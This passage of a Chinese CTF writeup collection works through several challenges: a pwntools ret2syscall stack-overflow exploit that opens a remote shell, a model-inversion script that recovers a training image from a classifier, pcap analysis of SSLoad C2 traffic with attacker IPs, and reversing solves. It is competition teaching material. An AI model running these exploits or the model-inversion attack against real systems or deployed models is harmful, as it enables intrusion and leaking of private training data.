6. 执行 `execve("/bin/sh", 0, 0)`

---

## exp

下面给出远程利用脚本。连接远程后，先发送 payload，拿到 shell 后自动尝试读取常见路径下的 flag。

```
from pwn import *
import time

context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'info'

HOST = '题目远程地址'
PORT = 题目远程端口

io = remote(HOST, PORT)

offset = 72

pop_rax = 0x40117e
pop_rdi = 0x401180
pop_rsi_rdx = 0x401182
syscall = 0x401185
binsh = 0x404040

payload  = b'A' * offset
payload += p64(pop_rax) + p64(59)              # rax = 59 -> execve
payload += p64(pop_rdi) + p64(binsh)           # rdi = "/bin/sh"
payload += p64(pop_rsi_rdx) + p64(0) + p64(0)  # rsi = 0, rdx = 0
payload += p64(syscall)

io.recvuntil(b'Do u know syscall?\n')
io.send(payload)

time.sleep(0.2)

io.sendline(
    b'cat /flag 2>/dev/null || '
    b'cat /flag.txt 2>/dev/null || '
    b'cat ./flag 2>/dev/null || '
    b'cat ./flag.txt 2>/dev/null || '
    b'cat /home/ctf/flag 2>/dev/null || '
    b'cat /home/ctf/flag.txt 2>/dev/null'
)

io.interactive()
```

---

## payload 解释

构造出的 ROP 链如下：

```
'A' * 72
pop rax ; ret        -> 59
pop rdi ; ret        -> 0x404040
pop rsi ; pop rdx ; ret -> 0, 0
syscall
```

对应的调用效果就是：

```
execve("/bin/sh", 0, 0);
```

这样程序不会回到原本逻辑，而是直接进入 shell。
一旦远程 shell 成功弹出，就可以读取 flag。

栈溢出偏移计算

看到 `buf[0x40]` 却 `read(..., 0x100)`，应立刻意识到存在溢出。
偏移计算为：

```
0x40 + 8 = 72
```

64 位 Linux syscall 调用约定

需要知道：

- `rax` = syscall 编号
- `rdi` / `rsi` / `rdx` = 前三个参数

以及：

```
execve 的 syscall 号是 59
```

ret2syscall 构造

当程序：

- 开了 NX
- 没法直接执行 shellcode
- 但又给了 `syscall` 和一组设置寄存器的 gadget

就可以直接构造系统调用，完成利用。

# EzAI-NaiveModel【中等】

## 题目分析

附件给出了 `train.py` 和训练完成后的 `model.pth`。这类题目的关键通常不在模型结构本身，而在**训练数据是如何构造的**。

阅读 `train.py` 后可以发现，题目自定义了一个 `FlagDataset`。其取样逻辑如下：

- 当 `idx` 为奇数时，返回同一张 `flag.png`，标签为 `1`；
- 当 `idx` 为偶数时，返回一张随机生成的 `28×28` 二值图，标签为 。

也就是说，这个数据集的正样本并不是一批同类图片，而是**唯一的一张 `flag.png` 被重复使用**。与此同时，负样本只是随机噪声图。训练前还对图片进行了灰度化和归一化处理：`ToTensor()` 后再执行 `Normalize((0.5,), (0.5,))`。

模型本身是一个非常简单的三层全连接网络：

- 输入维度 `28×28=784`
- 两层隐藏层：`512 -> 128`
- 输出层为 2 分类，最后接 `Softmax`。

训练 50 轮后，参数被保存为 `model.pth`。

由此可以判断，本题的核心并不是常规分类，而是一个典型的**模型反演（Model Inversion）**场景：由于正类只有一张固定图片，模型会显著记忆这张图的特征，因此可以通过优化输入，反推出最能被模型判为正类的图像，从而恢复出原始 `flag.png`。

---

## 解题思路

本题利用链可以概括为：

1. 按照 `train.py` 中的结构重建模型；
2. 加载 `model.pth` 参数；
3. 将输入图像本身视为可优化变量；
4. 通过梯度上升/下降不断调整输入，使模型对类别 `1` 的输出概率最大；
5. 将恢复结果做二值化和放大；
6. 观察图像内容并提取最终 flag。

由于训练集中的正样本只有一张，因此优化出来的“最像正类”的输入，会非常接近原始训练图。

---

## 关键点定位

这道题最关键的突破点有两个。

第一，必须从数据集构造看出：**正类样本只有一张图，被重复喂给模型训练**。这意味着模型学到的不是一个“类别分布”，而是在记忆某个特定模板。

第二，要意识到这类题目不需要“爆破图片”或“猜测 flag”，而是应该直接做**输入反演**。既然模型已经把那张图记住了，那么就让输入朝着“最容易被判成正类”的方向优化即可。

---

## 解题过程

重建网络

根据源码可直接还原模型结构：

```
class naive_model(torch.nn.Module):
    def __init__(self):
        super().__init__()
        self.fc1 = torch.nn.Linear(28 * 28, 512)
        self.fc2 = torch.nn.Linear(512, 128)
        self.fc3 = torch.nn.Linear(128, 2)

    def forward(self, x):
        x = torch.flatten(x, 1)
        x = torch.relu(self.fc1(x))
        x = torch.relu(self.fc2(x))
        x = torch.softmax(self.fc3(x), dim=-1)
        return x
```

随后加载 `model.pth` 参数即可。

优化输入图像

训练时输入已经被归一化到了接近 `[-1,1]` 的范围，因此反演时最好保持相同数据分布。

这里采用的做法是：

- 先定义一个随机张量 `z` 作为待优化变量；
- 用 `sigmoid(z)` 将其映射到 `[0,1]`；
- 再通过 `x = 2*p - 1` 映射到训练时的输入范围；
- 令模型输出中正类概率尽量大。

为了让恢复结果更接近真实黑白图像，可以加入一些简单的先验约束，例如：

- 总变分损失（TV Loss），抑制噪声；
- 二值化约束，使图像更接近 0/1 分布。

参考求解脚本

以下脚本可直接完成恢复过程：

```
import torch
import cv2
import numpy as np

class naive_model(torch.nn.Module):
    def __init__(self):
        super().__init__()
        self.fc1 = torch.nn.Linear(28 * 28, 512)
        self.fc2 = torch.nn.Linear(512, 128)
        self.fc3 = torch.nn.Linear(128, 2)

    def forward(self, x):
        x = torch.flatten(x, 1)
        x = torch.relu(self.fc1(x))
        x = torch.relu(self.fc2(x))
        x = torch.softmax(self.fc3(x), dim=-1)
        return x

def total_variation(p):
    tv1 = (p[:, :, :, 1:] - p[:, :, :, :-1]).abs().mean()
    tv2 = (p[:, :, 1:, :] - p[:, :, :-1, :]).abs().mean()
    return tv1 + tv2

def recover_once(model, steps=3000, lr=0.1):
    z = torch.randn(1, 1, 28, 28, requires_grad=True)
    opt = torch.optim.Adam([z], lr=lr)

    for _ in range(steps):
        p = torch.sigmoid(z)      # [0,1]
        x = 2 * p - 1             # normalize to [-1,1]

        out = model(x)
        cls_loss = -torch.log(out[:, 1] + 1e-8).mean()
        tv_loss = total_variation(p)
        binary_loss = (p * (1 - p)).mean()

        loss = cls_loss + 0.03 * tv_loss + 0.10 * binary_loss

        opt.zero_grad()
        loss.backward()
        opt.step()

    p = torch.sigmoid(z).detach().cpu().numpy()[0, 0]
    img = (p > 0.5).astype(np.uint8) * 255
    return img, out[:, 1].item()

def main():
    model = naive_model()
    state = torch.load("model.pth", map_location="cpu")
    model.load_state_dict(state)
    model.eval()

    best_img = None
    best_score = -1

    for i in range(10):
        img, score = recover_once(model)
        if score > best_score:
            best_score = score
            best_img = img
        print(f"[+] try {i}: class1 score = {score:.6f}")

    up = cv2.resize(best_img, (560, 560), interpolation=cv2.INTER_NEAREST)
    cv2.imwrite("recovered.png", best_img)
    cv2.imwrite("recovered_up.png", up)
    print("[+] saved: recovered.png / recovered_up.png")

if __name__ == "__main__":
    main()
```

---

## 恢复结果

对模型进行输入反演后，可以恢复出一张较清晰的黑白二维码图。将其放大后即可正常识别。

恢复图如下：

*[图片缺失: recovered_up]*

对二维码进行扫描，得到最终结果为：

```
flag{Simplified_MI_Attack}
```

---

## 最终 flag

```
flag{Simplified_MI_Attack}
```

# 宏病毒与 C2 通信【中等】

题目给出了一份流量包，描述为：

> 安全团队捕获了一段疑似带有定制化 SSLoad 与 Cobalt Strike 的后渗透流量，疑似是通过 Word 宏文档传输进来的。红队在攻击链的三个关键节点留下了标记，请拼凑出完整的 Flag。

这类题的核心不是单点爆破，而是**沿着攻击链还原完整事件**，从多个阶段里把碎片化标记提取出来，最后按顺序拼接。

从题意看，关注点主要有三类：

1. **初始投递 / 宏执行后的首轮联网**
2. **SSLoad 的注册与任务轮询**
3. **后续 DLL 载荷拉取，进入后渗透阶段**

## 整体流量梳理

先看受害主机的主要通信对象，可以很快发现内网主机 **10.4.18.169** 最可疑，和几个外部地址通信明显异常：

- `104.21.33.44:80`
- `85.239.53.219:80`
- `212.18.104.28:80`

其中这三段流量基本对应了整条攻击链：

- `104.21.33.44`：首轮投递 / 标记埋点
- `85.239.53.219`：SSLoad C2 通信
- `212.18.104.28`：后续 DLL 下载

题目说“疑似通过 Word 宏文档传进来”，但**在 pcap 里能直接看到的是宏执行之后的联网动作**，而不是 Word 文件本体本身。这一点要分清，不能把题目背景当成流量证据。

第一阶段：初始联网与首个标记

1. 可疑 DNS 请求

在 DNS 流量里，可以发现一条非常突兀的请求：

```
api.666c61677b4d336d3072795f.com
```

看到这类长十六进制子域名，第一反应就是**编码藏数据**。把子域名中的十六进制部分解码：

```
666c61677b4d336d3072795f
```

转成 ASCII 后得到：

```
flag{M3m0ry_
```

这就是 **第一段 Flag**。

这里为什么能判定它是标记而不是正常域名

因为：

- 正常业务域名不会把一串长 hex 直接塞进子域名里
- 解码后正好是 `flag{` 开头
- 题目明确说“红队在三个关键节点留下标记”

所以这不是普通 IOC，而是题目刻意埋下的第一段。

第二阶段：HTTP 投递流量中的第二段标记

紧接着，受害主机向伪装域名发起了两个请求：

```
GET /jquery-3.3.1.min.js?token=MHg3RjJBfQ== HTTP/1.1
Host: update.microsoft-cdn-services.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
```

以及：

```
GET /stager_config.bin HTTP/1.1
Host: update.microsoft-cdn-services.com
```

这里 `update.microsoft-cdn-services.com` 这个名字很像伪装微软 CDN 的钓鱼基础设施，明显不正常。

查看 `/stager_config.bin` 响应体

服务器返回：

```
HTTP/1.1 200 OK
Content-Type: application/octet-stream
```

响应体前部直接出现：

```
MZ...
Part2:R34d_By_P4ss_
```

`MZ` 说明它实际上是个 **PE 文件**，而不是普通配置文件。
而字符串：

```
Part2:R34d_By_P4ss_
```

已经很明显就是题目留下的 **第二段标记**。

因此第二段提取为：

```
R34d_By_P4ss_
```

第三阶段：URL 参数中的第三段标记

回到第一条 GET 请求：

```
GET /jquery-3.3.1.min.js?token=MHg3RjJBfQ== HTTP/1.1
```

这里 `token` 参数很可疑，通常这类题会做一层 Base64 伪装。

把：

```
MHg3RjJBfQ==
```

做 Base64 解码，得到：

```
0x7F2A}
```

这就是 **第三段 Flag**。

SSLoad 通信识别

拿到三段标记后，其实已经足够拼 Flag 了，但既然题目背景提到了 **定制化 SSLoad**，比赛提交时最好把攻击链说明清楚。

受害主机后续与 `85.239.53.219:80` 存在大量通信，其中最关键的一条是：

```
GET /api/g HTTP/1.1
Connection: Keep-Alive
Content-Type: LosAngeles
User-Agent: SSLoad/1.1
Host: 85.239.53.219
```

这里有两个很强的特征：

1. **User-Agent 直接写成 `SSLoad/1.1`**
2. 请求头里还有奇怪的 `Content-Type: LosAngeles`

这基本已经把家门报出来了。

主机注册信息

随后可以看到主机向 `/api/gateway` 提交注册信息：

```
{
  "version":"v1.3.1",
  "ip":"173.66.46.112",
  "domain":"PARTRIDGECLIFF",
  "hostname":"DESKTOP-PQB4TRZ",
  "arch":"x86",
  "os_version":"Windows 10.0.22631",
  "cur_user":"User",
  "owner":"LosAngeles"
}
```

这说明样本已经完成上线，开始向 C2 报送主机信息。

获取会话标识

服务端随后返回：

```
{"key": "niM4KBsKfD1cCxAkd", "id": "1f4b0ad7-0502-68bf-b0aa-fe57ec45c025"}
```

说明该恶意程序建立了自己的会话标识，后续请求大量出现：

```
POST /api/1f4b0ad7-0502-68bf-b0aa-fe57ec45c025/tasks HTTP/1.1
```

这是典型的**任务轮询模型**。

### 服务端下发密文任务

之后还能看到服务端返回一个 JSON：

```
{
  "id": "3332c182-4b2a-47dd-9dcf-d0e97bfe71d4",
  "job": "UqWI8J7rFYFeFS9hXnk9L9YFnVw50ohVZh+tASFW3EqCeWRoLOjJTIyw9CZSssMzURMSkT7u4T+VNKoCCmCzw53IHGwV"
}
```

其中 `job` 显然是经过编码或加密的任务内容。
虽然这道题做 Flag 不需要把它完全逆出来，但从行为上已经能确认：

- 样本先注册
- 然后持续轮询 `/tasks`
- 服务端下发任务
- 进入下一阶段载荷拉取

这和题目所说的 **定制化 SSLoad 后渗透链路**是吻合的。

后续 DLL 拉取与后渗透阶段

在后面的流量里，受害主机又向 `212.18.104.28:80` 发起请求：

```
GET /8080.dll HTTP/1.1
Host: 212.18.104.28
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 ...
```

服务端返回：

```
HTTP/1.1 200 OK
Content-Type: application/octet-stream
Content-Length: 1728000
```

也就是说，这里下载了一个 **体积约 1.7 MB 的 DLL**。

对该 DLL 做字符串查看，可以看到一段很有代表性的内容：

```
193.32.176.22:8080
cd
whoami
cat
pwd
mkdir
exit
```

这说明该 DLL 里已经包含了明显的**远控 / 命令执行语义**，可以视作后渗透阶段的重要载荷。

这里我会在 WP 里表述为：

> **从流量本身可以直接证实后续 DLL stage 被下载；结合题目背景，可判断已进入题目所说的后渗透阶段。**

这样写更稳，不会过度脑补。

三段 Flag 的提取与拼接

现在把三段整理出来：

DNS 十六进制子域名

原始内容：

```
api.666c61677b4d336d3072795f.com
```

十六进制解码后：

```
flag{M3m0ry_
```

`stager_config.bin` 响应体中的明文标记

响应体内容：

```
Part2:R34d_By_P4ss_
```

提取有效部分：

```
R34d_By_P4ss_
```

URL 参数中的 Base64

原始参数：

```
MHg3RjJBfQ==
```

Base64 解码后：

```
0x7F2A}
```

最终拼接

按攻击链顺序拼接：

```
flag{M3m0ry_ + R34d_By_P4ss_ + 0x7F2A}
```

得到最终 Flag：

```
flag{M3m0ry_R34d_By_P4ss_0x7F2A}
```

# funny_IDA

从题目名称 **idapractice** 可以看出，这道题的重点并不在复杂算法，而是在于考查选手对 **IDA 基础功能** 的掌握情况。将程序加载到 IDA 后，首先对样本进行初步观察，可以发现：

1. 程序为 **64 位 PE 可执行文件**；
2. 无明显加壳特征；
3. 带有调试信息痕迹，整体结构较为清晰；
4. 更适合从 **字符串与引用关系** 入手，而不是直接硬分析底层汇编。

因此，本题的核心思路是：

- 先从 **Strings** 窗口提取可疑字符串；
- 再通过 **Xref（交叉引用）** 回溯字符串的使用位置；
- 根据程序提示分析 **隐藏函数** 和 **导出函数**；
- 最后将分散的 flag 片段拼接得到完整结果。

静态分析过程

查看字符串信息

在 IDA 中打开字符串窗口后，可以看到多条明显与 flag 有关的提示信息，例如：

- `First part of the flag: %s`
- `Part2:R3v3rS1nG_`
- `You can try to find tricky_function to get part3!`
- `Do you know Exports?`
- `flag_part3`

这些字符串已经非常明确地说明：

- flag 被拆成了若干部分；
- 第一部分会在主流程中给出；
- 第二部分以字符串形式直接存在；
- 第三部分需要进入一个特殊函数 `tricky_function` 分析；
- 最后一部分与 **Exports（导出表）** 有关。

因此可以判断，本题本质上是一个“分段取 flag”的 IDA 基础练习题。

获取第一段 flag

对字符串 `First part of the flag: %s` 查看交叉引用，可以定位到主函数附近的输出逻辑。
在该处可以看到程序会将一个固定字符串作为 `%s` 参数传入输出函数。

对应内容为：

```
ID4_iS_
```

因此可以得到 flag 第一段：

```
ID4_iS_
```

获取第二段 flag

在字符串窗口中已经直接出现：

```
Part2:R3v3rS1nG_
```

该处前缀 `Part2:` 只是提示信息，真正需要提取的内容是：

```
R3v3rS1nG_
```

因此 flag 第二段为：

```
R3v3rS1nG_
```

获取第三段前半部分

程序中还给出了提示：

```
You can try to find tricky_function to get part3!
```

说明第三段并不会直接明文显示，而是需要进入 `tricky_function` 进行分析。

定位到该函数后，可以发现它并没有直接引用完整字符串，而是在栈上通过逐字节赋值的方式构造内容。对应逻辑本质上类似于：

```
buf[0] = 'P';
buf[1] = 'a';
buf[2] = 'r';
buf[3] = 't';
buf[4] = '3';
buf[5] = ':';
buf[6] = 'M';
buf[7] = '4';
buf[8] = 'd';
buf[9] = '3';
buf[10] = '_';
buf[11] = 'Y';
buf[12] = '0';
buf[13] = 'u';
buf[14] = '_';
```

将这些字符还原后，可以得到完整内容：

```
Part3:M4d3_Y0u_
```

去掉提示前缀 `Part3:` 后，真正的第三段前半部分为：

```
M4d3_Y0u_
```

获取最后一段 flag

题目字符串中还出现了：

```
Do you know Exports?
```

这说明最后一段并不在普通函数逻辑中，而是被藏在 **导出函数** 内。

打开 IDA 的 **Exports** 视图后，可以发现存在一个可疑导出函数：

```
?exported_secret@@YAXXZ
```

进入该导出函数分析，可以看到其内部通过连续调用 `putchar` 输出若干字符。逐个还原后得到：

```
L0v3
```

因此最后一段为：

```
L0v3
```

flag 拼接

将上面得到的各部分依次拼接：

1. `ID4_iS_`
2. `R3v3rS1nG_`
3. `M4d3_Y0u_`
4. `L0v3`

最终得到完整 flag：

```
ID4_iS_R3v3rS1nG_M4d3_Y0u_L0v3
```

若比赛平台要求标准格式，则提交为：

```
flag{ID4_iS_R3v3rS1nG_M4d3_Y0u_L0v3}
```

# xordbg

拿到程序后，先从主逻辑入手。程序开头很快就能看到一段明显的反调试检测：

```
40569e: 31 c9                 xor    %ecx,%ecx
4056a0: 31 d2                 xor    %edx,%edx
4056a2: 31 f6                 xor    %esi,%esi
4056a4: 31 ff                 xor    %edi,%edi
4056b9: e8 72 22 13 00        call   0x537930
4056be: 48 83 f8 ff           cmp    $0xffffffffffffffff,%rax
4056c2: 0f 84 98 0a 00 00     je     0x406160
```

四个参数全部清零，然后调用一个返回值为 `-1` 时进入异常分支的函数。
这个特征和 Linux 下的：

```
ptrace(PTRACE_TRACEME, 0, 0, 0)
```

高度一致。

也就是说，程序启动时会先检测是否被调试；如果检测失败，就会跳转到错误分支，打印类似 `No debugger allowed!` 的提示后退出。因此本题没有必要硬顶着动态调试，直接静态分析主逻辑即可。

输入格式定位

绕过开头的反调试后，程序开始处理输入。接下来很快能看到一段“先解密常量，再与输入前缀比较”的逻辑。

关键片段如下：

```
4057af: b9 05 00 00 00        mov    $0x5,%ecx
...
4057ff: e8 ac c4 00 00        call   0x411cb0
405804: ...                   ; 取子串
405812: e8 79 c5 00 00        call   0x411d90
```

这里 `ecx = 5`，说明程序在比较长度为 5 的前缀。把前面那段异或加密的常量还原后，可以直接得到：

```
flag{
```

因此输入必须以 `flag{` 开头。

接着，程序还会检查最后一个字符：

```
40582b: 48 8b 4c 24 38        mov    0x38(%rsp),%rcx
405830: 48 8b 44 24 30        mov    0x30(%rsp),%rax
405835: 80 7c 08 ff 7d        cmpb   $0x7d,-0x1(%rax,%rcx,1)
40583a: 0f 85 2d ff ff ff     jne    0x40576d
```

`0x7d` 对应 ASCII 字符 `}`，说明输入末尾还必须是右花括号。

长度校验

继续往下看，程序并不是直接拿整个输入去做最终计算，而是截取从下标 4 开始的那一段内容参与后续校验：

```
405840: 48 83 e9 04           sub    $0x4,%rcx
...
4058d1: 48 83 7c 24 38 18     cmpq   $0x18,0x38(%rsp)
4058d7: 0f 85 90 fe ff ff     jne    0x40576d
```

这里可以归纳出两个结论：

1. 程序会从 **下标 4** 开始取子串，也就是：

`input[4:]`

2. 这段子串长度必须为 `0x18 = 24`

由于 `input[4:]` 会把第 5 个字符 `{` 也包含进去，因此总长度为：

- 前 4 个字符：`flag`
- 从下标 4 开始的子串：24 字节

总长度为：

```
4 + 24 = 28
```

所以完整输入长度应为 **28 字节**。

运行环境字符串的提取

后续逻辑中，程序会读取一个系统文件：

```
405a77: e8 b4 83 0e 00        call   0x4ede30
405a84: 48 89 c2              mov    %rax,%rdx
405a87: be 00 04 00 00        mov    $0x400,%esi
405a8c: 4c 89 ef              mov    %r13,%rdi
405a8f: e8 ec 6f 0e 00        call   0x4eca80
```

结合前面字符串构造逻辑，可以确认这里读取的是：

```
/proc/version
```

随后程序只取前 `0x0e = 14` 个字节：

```
405aaa: 48 c7 44 24 58 0e 00 00 00   movq $0xe,0x58(%rsp)
```

而 Linux 系统下 `/proc/version` 的开头通常固定为：

```
Linux version ...
```

前 14 个字节正好是：

```
Linux version
```

也就是说，这 14 字节会作为后续某个解密阶段的密钥材料参与运算。

整体校验逻辑还原

综合程序行为，可以把校验流程概括为下面几步：

1. 先检查是否处于调试环境，如果是则直接退出。
2. 校验输入前缀必须为 `flag{`
3. 校验输入最后一个字符必须为 `}`
4. 要求 `input[4:]` 的长度为 24
5. 程序内部通过一个固定种子的 `MT19937-64` 生成伪随机序列
6. 连续丢弃大量随机数后，取两次 64 位输出拼成 128 位 AES 密钥
7. 使用该密钥对内置密文执行 **AES-CBC 解密**
8. AES 解出来的内容不是最终明文，而是一串 ASCII 十六进制文本
9. 将其转回字节数组后，再经过一层 **RC4-like** 逆运算
10. 这一层的密钥就是 `/proc/version` 的前 14 字节，即：

    `Linux version`
11. 最终得到的内容前面再补上 `flag`，即可还原出完整 flag

解题脚本

下面是整理后的脚本版本。
相较于原始版本，我主要做了这些修改：

- 类名、函数名、变量名全部重命名，更符合用途
- 注释改成更适合提交的表述
- 去掉不必要的临时命名，让脚本逻辑更顺
- 保留原始算法流程，不改变求解结果

```
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

U64_MASK = (1 << 64) - 1

class MT19937_64_Generator:
    def __init__(self, init_seed: int):
        self.state_size = 312
        self.offset = 156
        self.twist_const = 0xB5026F5AA96619E9
        self.upper_mask = 0xFFFFFFFF80000000
        self.lower_mask = 0x7FFFFFFF
        self.state = [0] * self.state_size
        self.index = self.state_size + 1
        self._init_state(init_seed)

    def _init_state(self, init_seed: int):
        self.state[0] = init_seed & U64_MASK
        for idx in range(1, self.state_size):
            prev = self.state[idx - 1]
            self.state[idx] = (
                6364136223846793005 * (prev ^ (prev >> 62)) + idx
            ) & U64_MASK
        self.index = self.state_size

    def _twist(self):
        for idx in range(self.state_size - self.offset):
            mix = (self.state[idx] & self.upper_mask) | (self.state[idx + 1] & self.lower_mask)
            self.state[idx] = self.state[idx + self.offset] ^ (mix >> 1) ^ (
                self.twist_const if (mix & 1) else 0
            )

        for idx in range(self.state_size - self.offset, self.state_size - 1):
            mix = (self.state[idx] & self.upper_mask) | (self.state[idx + 1] & self.lower_mask)
            self.state[idx] = self.state[idx + (self.offset - self.state_size)] ^ (mix >> 1) ^ (
                self.twist_const if (mix & 1) else 0
            )

        mix = (self.state[self.state_size - 1] & self.upper_mask) | (self.state[0] & self.lower_mask)
        self.state[self.state_size - 1] = self.state[self.offset - 1] ^ (mix >> 1) ^ (
            self.twist_const if (mix & 1) else 0
        )
        self.index = 0

    def next_u64(self) -> int:
        if self.index >= self.state_size:
            self._twist()

        value = self.state[self.index]
        self.index += 1

        value ^= (value >> 29) & 0x5555555555555555
        value ^= (value << 17) & 0x71D67FFFEDA60000
        value ^= (value << 37) & 0xFFF7EEE000000000
        value ^= value >> 43

        return value & U64_MASK

def derive_aes128_key() -> bytes:
    prng = MT19937_64_Generator(0x1BF52)

    for _ in range(0x1D4B42):
        prng.next_u64()

    first_half = prng.next_u64()
    second_half = prng.next_u64()

    return first_half.to_bytes(8, "little") + second_half.to_bytes(8, "little")

def reverse_rc4_like(cipher_bytes: bytes, stream_key: bytes) -> bytes:
    sbox = list(range(256))
    swap_index = 0

    # KSA
    for idx in range(256):
        swap_index = (swap_index + sbox[idx] + stream_key[idx % len(stream_key)]) & 0xFF
        sbox[idx], sbox[swap_index] = sbox[swap_index], sbox[idx]

    # PRGA + inverse transform
    i = 0
    j = 0
    plain = bytearray()

    for enc_byte in cipher_bytes:
        i = (i + 1) & 0xFF
        j = (j + sbox[i]) & 0xFF
        sbox[i], sbox[j] = sbox[j], sbox[i]
        keystream = sbox[(sbox[i] + sbox[j]) & 0xFF]

        dec_byte = ((enc_byte + 0x52) & 0xFF) ^ keystream
        plain.append(dec_byte)

    return bytes(plain)

def main():
    embedded_cipher_hex = (
        "0dd052404e4609d649d17bee44dc71a11d3a2bbfabff8c320333a06d61ef8223"
        "08176b16b1811fa769396d9d56e996b8"
    )

    aes_key = derive_aes128_key()
    aes_iv = bytes(range(16))

    aes_decryptor = Cipher(
        algorithms.AES(aes_key),
        modes.CBC(aes_iv)
    ).decryptor()

    hex_text_bytes = aes_decryptor.update(bytes.fromhex(embedded_cipher_hex)) + aes_decryptor.finalize()
    second_stage_cipher = bytes.fromhex(hex_text_bytes.decode())

    proc_version_prefix = b"Linux version "
    recovered_tail = reverse_rc4_like(second_stage_cipher, proc_version_prefix)

    final_flag = b"flag" + recovered_tail

    print("[+] AES key:", aes_key.hex())
    print("[+] stage2 hex text:", hex_text_bytes.decode())
    print("[+] flag:", final_flag.decode())

if __name__ == "__main__":
    main()
```

# 0Day 载荷投递【困难】

定位原始流量样本

先对题目流量做整体浏览，可以很快提取出几个较强的 IOC：

- 目标地址：`104.164.55.44:443`
- SNI / 明文特征：`easystatus.company`
- 整体通信形态与常见恶意流量公开案例高度相似

根据这些线索，可以对应到 malware-traffic-analysis.net 的公开样本：

```
2025-10-01: possible Rhadamanthys disguised as cracked version of popular software
```

下载对应的原始流量并解压后，得到：

```
original.pcap
```

压缩包密码为该站点规则中给出的：

```
infected_20251001
```

至此，题目的分析思路已经明确：
**将 challenge pcap 与该公开原始样本进行逐包对齐和差分。**

对齐题目流量与原始流量

先比较两个 pcap 的总包数：

- `original.pcap`：`2537` 包
- `CTF_Abyss_InPlace_Parasite_Fixed.pcap`：`2538` 包

可以看出，题目包比原始包多出 1 个数据包。继续检查前几包后发现，差异集中在最开头：

- 原始包开头是 1 组正常 DNS 查询/响应
- 题目包最前面额外插入了 2 条伪造 DNS 查询

因此，从前 3 个包之后开始，两个流量包基本可以按如下方式对齐：

```
challenge 包序号 = original 包序号 + 1
```

在完成整体对齐后，可以将真正的有效藏点归纳为 5 组：

1. 开头新增的 2 条 DNS 查询
2. 中间 1 处 TLS 应用层 payload 被替换
3. 中间 1 组 TCP Window 字段被替换
4. 末尾 1 处 payload 尾部数据被替换

也就是说，本题的 flag 并不是直接出现在某一条流量里，而是被拆成 5 段，分别埋在这些差异点中。

五段碎片提取

下载入口

题目包第 1 个包是一条伪造的 DNS 查询，其查询名为：

```
auth-72335a7b67616c66.com
```

提取中间的十六进制字符串：

```
72335a7b67616c66
```

转为字节后得到：

```
r3Z{galf
```

再逆序可还原为：

```
flag{Z3r
```

得到第一段碎片：

```
flag{Z3r
```

脚本执行

题目包第 2 个包同样是一条伪造 DNS 查询，其查询名为：

```
cdn-%44%33%6c%31%76.net
```

先进行 URL 解码：

```
cdn-D3l1v.net
```

提取中间标识即可得到第二段碎片：

```
D3l1v
```

C2 通信

完成整体对齐后，可以确定：

- 原始包第 `796` 包
- 对应题目包第 `797` 包

对这一位置的 TLS Application Data 做差分后，可以看到其中一段二进制数据被替换为：

```
GBPUINDZL5IA===
```

对其进行 Base32 解码，得到：

```
0_D4y_P
```

因此第三段碎片为：

```
0_D4y_P
```

横向探测

继续对齐后发现：

- 题目包第 `1262` 到 `1273` 包

这一组包的 payload 本身没有变化，但 **TCP Window** 字段被批量改写。
将这些 Window 值依次取出，得到：

```
0x6200 0x6900 0x4d00 0x3200 0x6100 0x6d00 0x3400 0x2b00 0x4200 0x5100 0x3d00 0x3d00
```

观察可知，高字节部分分别为：

```
62 69 4d 32 61 6d 34 2b 42 51 3d 3d
```

转成 ASCII 后即为：

```
biM2am4+BQ==
```

先做 Base64 解码，再对结果逐字节异或 `0x5A`，即可恢复出第四段碎片。

复现代码如下：

```
import base64

encoded_window_bytes = b"biM2am4+BQ=="
decoded_window_bytes = base64.b64decode(encoded_window_bytes)
window_fragment = bytes(byte ^ 0x5A for byte in decoded_window_bytes).decode()

print(window_fragment)  # 4yl04d_
```

输出结果为：

```
4yl04d_
```

因此第四段碎片为：

```
4yl04d_
```

数据外带

最后，在流量尾部差分中可以确定：

- 原始包第 `2522` 包
- 对应题目包第 `2523` 包

这一位置的 payload 尾部二进制被替换为：

```
M3J5X1h9
```

对其进行 Base64 解码，得到：

```
3ry_X}
```

因此第五段碎片为：

```
3ry_X}
```

碎片重组

至此，提取出的 5 段字符串分别为：

```
flag{Z3r
D3l1v
0_D4y_P
4yl04d_
3ry_X}
```

注意这里不能简单地按照“出现顺序”直接机械拼接，而是要结合题意中“碎片被切开隐藏”的描述，根据语义进行重组。
将其整理后可得到完整、可读的 flag：

```
flag{Z3r0_D4y_P4yl04d_D3l1v3ry_X}
```

[云枢杯 2025 WriteUp 合集](https://grrchmy.cn/2026/04/22/yun-shu-bei-2025-writeup-he-ji/)
<https://grrchmy.cn/2026/04/22/yun-shu-bei-2025-writeup-he-ji/>

作者
:   清屿

发布于
:   2026年4月22日

更新于
:   2026年4月22日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#云枢杯](https://grrchmy.cn/tag/%e4%ba%91%e6%9e%a2%e6%9d%af/)
